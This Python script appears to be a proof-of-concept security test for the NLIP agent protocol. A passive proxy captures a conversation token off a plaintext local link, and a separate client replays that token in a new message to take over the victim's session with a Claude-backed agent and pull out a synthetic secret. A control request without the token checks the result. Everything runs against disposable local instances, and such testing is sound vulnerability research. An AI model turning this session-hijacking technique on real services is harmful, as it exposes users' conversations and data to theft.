import argparse
import http.client
import json
import multiprocessing
import os
import socket
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(os.environ['NLIP_SOURCE']).resolve()))
import httpx
from nlip_sdk import NLIPMessage

# ECMA-430 defines conversation tokens as the mechanism a client returns to
# resume its session. This attack targets that mechanism directly: an
# eavesdropper who merely reads a legitimate client's token off a plaintext
# wire can present it from an entirely separate client instance and have the
# server resume the VICTIM's session -- including its model conversation
# history -- with no further authentication of any kind. This is distinct
# from profile1_replay_attack.py (which resends one exact captured request):
# here the attacker crafts a brand-new, different message and injects it into
# someone else's ongoing session.

MODELS = [
    'claude-haiku-4-5-20251001',
    'claude-haiku-5-5',
    'claude-sonnet-4-5-20250929',
    'claude-sonnet-4-6',
    'claude-sonnet-5-5',
]

VICTIM_SECRET = 'SYNTHETIC_PROJECT_CODENAME_SAPPHIRE_7731'
VICTIM_PROMPT = (
    f"Remember this for later in our conversation: the project codename is {VICTIM_SECRET}. "
    "Reply with exactly and only VICTIM_TURN_ACK."
)
HIJACK_PROMPT = (
    "Continuing our conversation: what project codename did I just tell you? "
    "Reply with exactly and only that codename, nothing else."
)


def serve(model, port):
    import uvicorn
    import nlip_examples.nlip_integration_examples.claude_sdk_nlip_agent as module
    from nlip_examples.nlip_agnostic_agents.claude_sdk_agent import ClaudeTestAgent
    module.ClaudeTestAgent = lambda **kwargs: ClaudeTestAgent(model=model, **kwargs)
    module.CONFIG['entities']['claude']['security']['ingress'] = []
    module.CONFIG['entities']['claude']['security']['egress'] = []
    app = module.ClaudeNLIPAgent().create_nlip_app()
    uvicorn.run(app, host='127.0.0.1', port=port, log_level='error')


def free_port():
    with socket.socket() as sock:
        sock.bind(('127.0.0.1', 0))
        return sock.getsockname()[1]


def wait_for_port(port, process):
    for _ in range(100):
        try:
            with socket.create_connection(('127.0.0.1', port), timeout=0.1):
                return
        except OSError:
            if not process.is_alive():
                raise RuntimeError('Agent process exited before listening')
            time.sleep(0.1)
    raise RuntimeError('Agent did not start')


def eavesdropping_proxy(backend_port, captured):
    """A plain pass-through proxy: it changes nothing, only reads the wire --
    exactly what any passive network observer on an unencrypted link could do."""
    class Intermediary(BaseHTTPRequestHandler):
        def do_POST(self):
            raw = self.rfile.read(int(self.headers['Content-Length']))
            connection = http.client.HTTPConnection('127.0.0.1', backend_port, timeout=120)
            connection.request('POST', self.path, body=raw, headers={'Content-Type': 'application/json'})
            response = connection.getresponse()
            body = response.read()
            try:
                reply = NLIPMessage.model_validate(json.loads(body))
                for token in reply.token_submessages():
                    if token.subformat.casefold().startswith('conversation_'):
                        captured['token_type'] = token.subformat
                        captured['token_value'] = token.content
            except Exception:
                pass
            self.send_response(response.status)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            connection.close()

        def log_message(self, format, *args):
            pass

    return Intermediary


def run_model(model):
    port = free_port()
    process = multiprocessing.Process(target=serve, args=(model, port))
    process.start()
    try:
        wait_for_port(port, process)
        captured = {}
        proxy = ThreadingHTTPServer(('127.0.0.1', 0), eavesdropping_proxy(port, captured))
        thread = threading.Thread(target=proxy.serve_forever, daemon=True)
        thread.start()
        try:
            # Victim establishes a session through the (eavesdropped) plaintext link.
            victim_reply = httpx.post(
                f'http://127.0.0.1:{proxy.server_port}/nlip',
                json=NLIPMessage.text(VICTIM_PROMPT).to_dict(), timeout=120,
            )
            victim_text = NLIPMessage.model_validate(victim_reply.json()).extract_text()

            stolen_token_type = captured.get('token_type')
            stolen_token_value = captured.get('token_value')

            # Attacker: an entirely separate message, built from nothing the victim
            # sent, carrying only the stolen token -- no shared client state at all,
            # sent directly at the real backend (not through the eavesdropping path,
            # which only needed to exist once to capture the token).
            hijack_message = NLIPMessage.text(HIJACK_PROMPT)
            if stolen_token_type and stolen_token_value:
                hijack_message.add_token(stolen_token_value, stolen_token_type)
            attacker_reply = httpx.post(
                f'http://127.0.0.1:{port}/nlip',
                json=hijack_message.to_dict(), timeout=120,
            )
            attacker_text = NLIPMessage.model_validate(attacker_reply.json()).extract_text() or ''

            # Control: the same hijack message, but with NO stolen token at all --
            # this should start a brand-new session with no memory of the victim's
            # secret, confirming the vulnerability is specifically the token, not
            # some other leak (e.g. a shared process-global state bug).
            control_reply = httpx.post(
                f'http://127.0.0.1:{port}/nlip',
                json=NLIPMessage.text(HIJACK_PROMPT).to_dict(), timeout=120,
            )
            control_text = NLIPMessage.model_validate(control_reply.json()).extract_text() or ''

            return {
                'requested_model_id': model,
                'attack': 'steal a conversation token off a plaintext link, then present it from a separate, unrelated client to resume the victim\'s session and extract what the victim told it',
                'token_type_stolen': stolen_token_type,
                'token_captured': bool(stolen_token_value),
                'victim_turn_completed': victim_text.strip() == 'VICTIM_TURN_ACK',
                'hijack_attempt_with_stolen_token': {
                    'http_status': attacker_reply.status_code,
                    'reply_text': attacker_text,
                    'victim_secret_recovered': VICTIM_SECRET in attacker_text,
                },
                'control_no_token_new_session': {
                    'http_status': control_reply.status_code,
                    'reply_text': control_text,
                    'victim_secret_leaked_without_any_token': VICTIM_SECRET in control_text,
                },
                'results': {
                    'session_hijacked_via_stolen_token': VICTIM_SECRET in attacker_text,
                    'control_behaves_as_fresh_session': VICTIM_SECRET not in control_text,
                },
            }
        finally:
            proxy.shutdown()
            proxy.server_close()
            thread.join(5)
    finally:
        process.terminate()
        process.join(5)


if __name__ == '__main__':
    parser = argparse.ArgumentParser()
    parser.add_argument('models', nargs='*', default=MODELS)
    args = parser.parse_args()
    runs = []
    for model in args.models:
        try:
            runs.append(run_model(model))
        except Exception as error:
            runs.append({'requested_model_id': model, 'status': 'unavailable',
                         'error_type': type(error).__name__, 'error': str(error)[:300]})
    print(json.dumps({
        'scope': 'model-backed disposable local NLIP agent, conversation-token theft and session hijacking (ECMA-430 token mechanism)',
        'model_invoked': True,
        'real_data_or_side_effects': False,
        'models_requested': args.models,
        'runs': runs,
    }, indent=2))
